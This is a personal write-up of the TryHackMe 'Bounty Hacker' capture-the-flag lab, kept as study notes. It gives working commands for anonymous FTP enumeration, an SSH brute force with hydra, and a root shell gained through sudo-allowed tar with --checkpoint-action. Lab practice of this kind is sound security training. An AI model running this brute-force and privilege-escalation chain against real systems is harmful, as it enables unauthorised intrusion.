# Bounty Hacker

| Field      | Value                                   |
| ---------- | --------------------------------------- |
| Platform   | TryHackMe                               |
| Difficulty | Easy                                    |
| Link       | https://tryhackme.com/room/cowboyhacker |
| Plan phase | 1.3 Easy CTFs II                        |
| Date       | 2026-12-14                              |
| Time spent | 20 min                                  |

## Summary
Anonymous FTP leaks a task list (revealing the username `lin`) and a password
wordlist. SSH brute force gives a foothold as `lin`; privilege escalation to
root via a sudo-allowed `tar` binary (GTFOBins `--checkpoint-action`).

## Recon
```bash
nmap -sC -sV <IP>
```
**Open ports & services:**

| Port | Service | Version | Notes |
| --- | --- | --- | --- |
| 21 | FTP | vsftpd | Anonymous login allowed |
| 22 | SSH | OpenSSH | Brute-force target |
| 80 | HTTP | Apache | Static page, no foothold |

## Enumeration
Anonymous FTP login exposed two files:
```bash
ftp <IP>        # user: anonymous, no password
# get task.txt, get locks.txt
```
- `task.txt` → signed **-lin** → username = `lin`
- `locks.txt` → list of candidate passwords (wordlist)

## Initial Access (Foothold)
Brute-forced SSH using the recovered username and wordlist:
```bash
hydra -l lin -P locks.txt ssh://<IP>
```
→ valid credentials, then:
```bash
ssh lin@<IP>
cat user.txt
```

## Privilege Escalation
Checked sudo rights:
```bash
sudo -l            # (root) /bin/tar
```
`tar` runnable as root → GTFOBins (Sudo section). Abuse the
`--checkpoint-action` option to spawn a root shell:
```bash
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
id                 # uid=0(root)
cat /root/root.txt
```

## Flags
- [x] user — `~/user.txt`
- [x] root — `/root/root.txt`
- Username: lin
- Service brute-forced: SSH

## Lessons Learned
- New technique or tool: GTFOBins `tar --checkpoint-action=exec` for sudo privesc.
- Mistake to avoid next time: ran the GTFOBins command **without `sudo`** first →
  shell spawned as the normal user. For a `sudo -l` entry, the exploit command
  MUST start with `sudo` (use GTFOBins' *Sudo* section, not SUID).
- Add to Obsidian notes: anonymous FTP is free recon — always check it; a
  signature/name in a dropped file is often the username to brute-force.

## References
- GTFOBins — https://gtfobins.github.io/gtfobins/tar/